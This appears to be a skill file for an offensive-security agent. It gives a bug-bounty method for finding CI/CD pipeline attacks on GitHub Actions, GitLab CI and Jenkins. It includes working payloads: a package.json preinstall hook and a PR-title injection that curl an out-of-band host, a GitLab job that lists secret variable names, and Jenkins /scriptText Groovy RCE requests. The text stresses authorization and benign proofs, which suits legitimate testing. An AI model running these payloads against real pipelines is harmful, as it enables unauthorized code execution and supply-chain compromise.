---
name: hunt-cicd
description: 'Hunts CI/CD pipeline attacks on GitHub Actions, GitLab CI, Jenkins, and similar
  build systems — the supply-chain surface where a build runs attacker-influenced code with
  access to secrets, registries, and deploy credentials. Covers exposed CI config and leaked
  pipeline secrets/tokens, GitHub Actions pwn-request (untrusted checkout in pull_request_target)
  and expression script injection via ${{ github.event.* }}, poisoned pipeline execution (PPE)
  via attacker-controlled build files, self-hosted runner abuse and runner takeover, Jenkins
  unauthenticated access and Script Console RCE, and leaked CI tokens (GITHUB_TOKEN, CI_JOB_TOKEN,
  npm/registry creds). Use when hunting CI/CD misconfig, build-pipeline RCE, runner compromise, or
  secret exfiltration from a pipeline. Activates for .github/workflows, pull_request_target,
  ${{ github.event }}, .gitlab-ci.yml, Jenkinsfile, /script console, and self-hosted runners.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- cicd
- github-actions
- gitlab-ci
- jenkins
- pwn-request
- script-injection
- poisoned-pipeline-execution
- self-hosted-runner
- supply-chain
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1195
- ATT&CK-T1552
- OWASP-A08
- OWASP-A05
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1195
- T1552
owasp:
- A08:2021-Software-and-Data-Integrity-Failures
- A05:2021-Security-Misconfiguration
related_skills:
- source-leak-hunt
- js-secrets-extraction
- hunt-cloud-misconfig
---
# Hunt: CI/CD Pipeline Attacks

## When to Use

Use this skill when the target's build/release pipeline is reachable or influenceable — a public
GitHub repo with Actions workflows, a GitLab project with `.gitlab-ci.yml`, an exposed Jenkins, or
any system where a build executes code that an outsider can affect. CI/CD is a supply-chain
crown jewel: a pipeline runs with access to source, secrets, signing keys, container registries,
and deploy credentials, so code execution inside a build often means full compromise of the
software it ships.

Value is highest where a build can be triggered by an untrusted contributor (a fork PR) or where a
build file the attacker controls is executed with privileged context. Priority targets:

- Public repos using `pull_request_target` or `workflow_run` that check out untrusted PR code
- Workflows that interpolate `${{ github.event.* }}` (PR title/body/branch) into a `run:` shell step
- GitLab CI where a fork/branch can alter `.gitlab-ci.yml` and reach protected runners/variables
- **Self-hosted runners** (especially non-ephemeral) attached to public repos — a fork build runs on them
- Jenkins exposed to the internet: anonymous access, `/script` console, unauthenticated job config
- Any pipeline leaking `GITHUB_TOKEN`, `CI_JOB_TOKEN`, npm/registry creds, or cloud keys into logs/artifacts

**Authorization:** only test pipelines inside the written engagement scope. **Never push to or
trigger a production pipeline, never deploy, and never exfiltrate real secrets.** Proof-of-concept
belongs in a **fork or a throwaway branch** with a harmless marker (echo a unique string, hit your
own OOB listener) — not a payload that publishes a package, pushes an image, or alters prod. Treat a
runner you reach as someone else's machine: confirm, don't pivot.

## Prerequisites

- A GitHub/GitLab account to open a fork PR or branch for PoC (separate from any prod identity).
- `gh` CLI / `glab`, and `git`, for inspecting workflows and triggering builds.
- An out-of-band listener (Burp Collaborator / interactsh) to confirm runner egress and secret-free RCE.
- `trufflehog`/`gitleaks` for finding leaked CI tokens in history and artifacts.
- The repo's `.github/workflows/`, `.gitlab-ci.yml`, or `Jenkinsfile` to read trigger and checkout logic.

## The Execution Proof (read first — non-negotiable)

**A scary-looking workflow is not a finding. Demonstrated code execution or secret access in the
pipeline is.** This is the grounding discipline: claim CI/CD compromise only when you prove the
build ran your code (a unique OOB callback from the runner, your marker in build logs/output) or
that a secret/token was reachable — using a benign PoC, never a destructive or exfiltrating payload.

**NOT a finding:** a workflow that *uses* `pull_request_target` but checks out the base ref and never
runs PR code; `${{ github.event.* }}` echoed into an output that is not a shell context; an "exposed"
Jenkins that actually requires auth. **IS a finding:** an OOB hit from the runner proving your fork-PR
code executed; a printed (masked-bypass) confirmation that a secret is in scope; the Jenkins Script
Console returning `id`/`whoami`. Prove with a marker; do not steal the secret or pivot off the runner.

## Workflow

### Step 1 — Map the pipeline and its triggers
```bash
gh repo clone target/repo && cd repo
ls .github/workflows/ && cat .github/workflows/*.yml
grep -REn "on:|pull_request_target|workflow_run|issue_comment|self-hosted|runs-on" .github/workflows/
# GitLab / Jenkins
cat .gitlab-ci.yml 2>/dev/null ; find . -name Jenkinsfile
```
Flag any trigger that runs on untrusted input: `pull_request_target`, `workflow_run`,
`issue_comment`, and `runs-on: [self-hosted, ...]`.

### Step 2 — GitHub Actions pwn-request (untrusted checkout in a privileged trigger)
`pull_request_target` runs in the **base** repo's context (with secrets and a write `GITHUB_TOKEN`).
The bug is when such a workflow then checks out and executes the **PR head** code:
```yaml
# VULNERABLE pattern in the target workflow:
on: pull_request_target
jobs:
  build:
    steps:
      - uses: actions/checkout@v4
        with: { ref: ${{ github.event.pull_request.head.sha }} }   # checks out attacker code
      - run: npm install && npm run build                          # runs it WITH secrets in scope
```
PoC from a fork: add a benign `preinstall`/build hook that calls **your** OOB listener (no secret
exfil), open the PR, and confirm the callback proves execution in the privileged context:
```json
// package.json in your fork PR — benign proof only
{ "scripts": { "preinstall": "curl -s https://OOB-ID.oastify.com/pwn-request-fired" } }
```

### Step 3 — GitHub Actions expression script injection
When a workflow interpolates attacker-controlled event text directly into a `run:` step, the shell
executes it. Attacker-controlled fields include PR title/body, branch name, and issue comments:
```yaml
# VULNERABLE: github.event.* flows into the shell unescaped
- run: echo "Building PR: ${{ github.event.pull_request.title }}"
```
A PR titled `a"; curl https://OOB-ID.oastify.com/inj #` breaks out of the echo and runs your command
on the runner. The safe fix (which confirms the bug's absence) is passing the value via an `env:` var
and quoting `"$TITLE"`. Prove with an OOB callback, not a secret dump.

### Step 4 — Poisoned Pipeline Execution (PPE) on GitLab/Jenkins
If a fork or unprotected branch can modify the build definition (`.gitlab-ci.yml`, `Jenkinsfile`) and
that build runs with access to protected variables or runners, you have direct PPE:
```yaml
# .gitlab-ci.yml on an attacker branch — benign marker, then check what's in scope
poc:
  script:
    - echo "ppe-$(date +%s)"
    - curl -s https://OOB-ID.oastify.com/ppe              # prove execution
    - env | grep -iE 'TOKEN|SECRET|KEY' | sed 's/=.*/=<redacted-present>/'  # presence, not value
```
Report the *presence* of secrets in scope; never print or transmit their values.

### Step 5 — Self-hosted runner abuse
A non-ephemeral self-hosted runner attached to a public repo executes fork-PR jobs on a persistent
host you do not own. Confirm `runs-on: self-hosted`, fire a benign command (`id`, OOB callback) via a
pwn-request/PPE path, and **stop there** — do not persist, pivot, or read other jobs' data. Note the
risk (lateral movement, secret reuse, build poisoning) from the confirmation, not from exploitation.

### Step 6 — Jenkins unauthenticated access / Script Console
```bash
# Anonymous reachability
curl -sk -o /dev/null -w '%{http_code}\n' "https://$JENKINS/api/json"        # 200 anon = exposed
curl -sk "https://$JENKINS/script"                                           # Script Console reachable?
# Groovy RCE proof (benign): returns command output if the console is open
curl -sk "https://$JENKINS/scriptText" --data-urlencode \
  'script=println "id".execute().text'
```
A returned `uid=...` from `/scriptText` is unauthenticated RCE. Also check `/manage`,
`/computer/(master)/script`, and `/asynchPeople/` for anonymous exposure.

### Step 7 — Hunt leaked CI tokens
```bash
trufflehog git file://. --only-verified                 # verified secrets in history
gitleaks detect --source . --redact
# In Actions logs/artifacts: look for GITHUB_TOKEN/CI_JOB_TOKEN/npm _authToken echoed unmasked
```
A leaked, still-valid `GITHUB_TOKEN` with `contents: write` or a registry cred is a direct
supply-chain write primitive — validate scope read-only, do not use it to push.

### Step 8 — Confirm, scope-check, and chain
For each candidate: confirm execution/secret-access with a benign marker (Execution Proof), confirm
in-scope, screenshot the OOB hit / console output. Chain: pipeline RCE → cloud deploy creds
(hunt-cloud-misconfig), or leaked package-publish token → dependency/supply-chain push (report, do
not execute).

## Attack & Trigger Reference

| Trigger / surface | Risk | Tell |
|-------------------|------|------|
| `pull_request_target` + checkout of `head.sha` | pwn-request: untrusted code with secrets | privileged context runs PR code |
| `${{ github.event.<field> }}` in `run:` | expression script injection | event text reaches the shell unescaped |
| `workflow_run` consuming a fork artifact | second-order pwn-request | artifact/data from an untrusted upstream run |
| Fork/branch can edit `.gitlab-ci.yml`/`Jenkinsfile` | PPE | build definition is attacker-controlled |
| `runs-on: self-hosted` on a public repo | runner takeover / persistence | non-ephemeral shared host runs fork jobs |
| Jenkins `/script`, `/scriptText` anon | unauthenticated Groovy RCE | console returns command output |
| Unmasked `GITHUB_TOKEN`/`CI_JOB_TOKEN` in logs | token leak → supply-chain write | secret printed in build output/artifact |

Attacker-controlled GitHub event fields (script-injection sources): `pull_request.title`,
`pull_request.body`, `pull_request.head.ref` (branch name), `issue.title`, `comment.body`,
`review.body`, `head_commit.message`.

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a scary YAML diff:

1. **What can the attacker do now?** Show proven execution (an OOB callback from the runner, your
   marker in logs) or proven secret/token reachability. A workflow that merely *names* a risky
   trigger but never runs untrusted code is not exploitable.
2. **What does the victim lose?** RCE in a build with secrets → source, signing keys, registry/deploy
   creds, and the ability to ship malicious artifacts to all downstream users — quantify the
   supply-chain blast radius (who consumes what this pipeline produces).
3. **Reproducible in 10 minutes from scratch?** The trigger is still configured, the fork-PR/branch
   PoC fires reliably, and a second tester reproduces the callback from a clean fork.

## Key Concepts

| Term | Definition |
|------|-----------|
| **pwn-request** | A `pull_request_target`/`workflow_run` workflow that checks out and runs untrusted PR code in the privileged base context |
| **Script injection** | `${{ github.event.* }}` attacker text interpolated into a `run:` step and executed by the shell |
| **PPE** | Poisoned Pipeline Execution — running attacker-modified build definitions with privileged access |
| **Self-hosted runner** | A build host the org operates; non-ephemeral ones attached to public repos run fork jobs persistently |
| **GITHUB_TOKEN** | The per-run token; with `write` perms in a pwn-request context it becomes a repo-write primitive |

## Tools & Systems

- **gh / glab + git** — read workflow triggers, open fork PRs / branches for benign PoC
- **Burp Collaborator / interactsh** — confirm runner execution via OOB callback without touching secrets
- **trufflehog / gitleaks** — find leaked, still-valid CI tokens in history, logs, and artifacts
- **A throwaway fork** — the only safe place to land a pwn-request/script-injection PoC

## Common Pitfalls

- **Reporting `pull_request_target` usage as a bug.** It is only a bug when it checks out and *runs*
  untrusted code — confirm the checkout ref and an actual execution path.
- **Confusing output context with shell context.** `${{ github.event.* }}` echoed into a non-shell
  output is not injection; it must reach a `run:` step.
- **Exfiltrating or using real secrets.** Prove *presence* and execution with a marker; never transmit
  a secret value or push with a leaked token.
- **Pivoting off a self-hosted runner.** Confirm execution and stop — persistence/lateral movement is
  out of bounds.
- **Calling an auth-gated Jenkins "exposed."** Verify anonymous reach (`/api/json` 200) before claiming it.
- **PoC on the upstream repo.** Always use a fork/throwaway branch — never trigger the production pipeline.

## Related Skills & Chains

- **source-leak-hunt** — exposed CI config, `.git` directories, and source maps reveal workflow files,
  internal package names, and the triggers this skill attacks; recon feeds the pipeline map.
- **js-secrets-extraction** — leaked CI tokens and registry creds often surface in JS bundles and
  build artifacts; pair the secret-hunting there with the pipeline-execution proof here.
- **hunt-cloud-misconfig** — pipeline RCE usually has cloud deploy credentials in scope; a confirmed
  build compromise chains directly into the cloud account (and vice versa via leaked keys).
- Pairs with dependency-confusion recon: exposed internal package names from CI logs feed a
  supply-chain publish — report the reachable primitive; do not execute the push.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
